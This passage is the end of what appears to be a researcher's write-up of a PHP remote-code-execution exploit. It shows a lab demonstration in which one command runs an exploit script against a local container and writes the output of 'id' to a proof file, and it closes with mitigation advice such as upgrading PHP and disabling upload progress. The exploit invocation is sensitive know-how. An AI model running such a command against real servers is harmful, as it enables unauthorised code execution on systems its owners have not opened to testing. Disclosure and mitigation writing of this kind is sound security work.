![Initial container setup](/writeups//assets/images/php2shell_init_target_container.png)

As you can see, the file `proof.txt` (created in the compose file) is currently empty. Let's now run the exploit: `python3 attacker/exploit.py --cmd 'id>/proof.txt' --retries 5 --no-gdb -u http://127.0.0.1:8098/index.php`

![Running the exploit](/writeups//assets/images/php2shell_run_exploit.png)

And after the exploit finished running, I tried reading the contents of `proof.txt` again, and now we can see that we achieved RCE with the www-data user, under which PHP is running.

![Results](/writeups//assets/images/php2shell_result_target_container.png)

## What about FastCGI and similar instead of Apache?

I've seen this question pop up online, but unfortunately, the issue is in PHP's request and session handling, so using FastCGI/PHP-FPM (or whatever else) instead of Apache `mod_php` should not make an affected PHP version safe. However, this proof of concept was tested against a specific Apache prefork + `mod_php` setup. Different SAPIs and worker lifecycles can change whether the same request sequence is exploitable. This specific exploit, however, obviously would not work on other setups.

# How to mitigate all of this

Finally, let's get to a slightly more productive topic - mitigations :)

The number 1 fix is obviously to upgrade PHP to a patched release or to apply your distribution's patched package. All other mitigation steps might help, but will not resolve the core issue. As a temporary measure, on systems where upload progress is not needed, disable it with `session.upload_progress.enabled = Off` and set `display_errors` to disabled in order to limit information disclosure. These steps would prevent this specific exploit from working, but again, this is not a foolproof solution, so please don't just set & forget :)

Anyways, this is about it for this writeup. It's been a few weeks in the making (i'm slow), but it's fun. See you presumably next year!
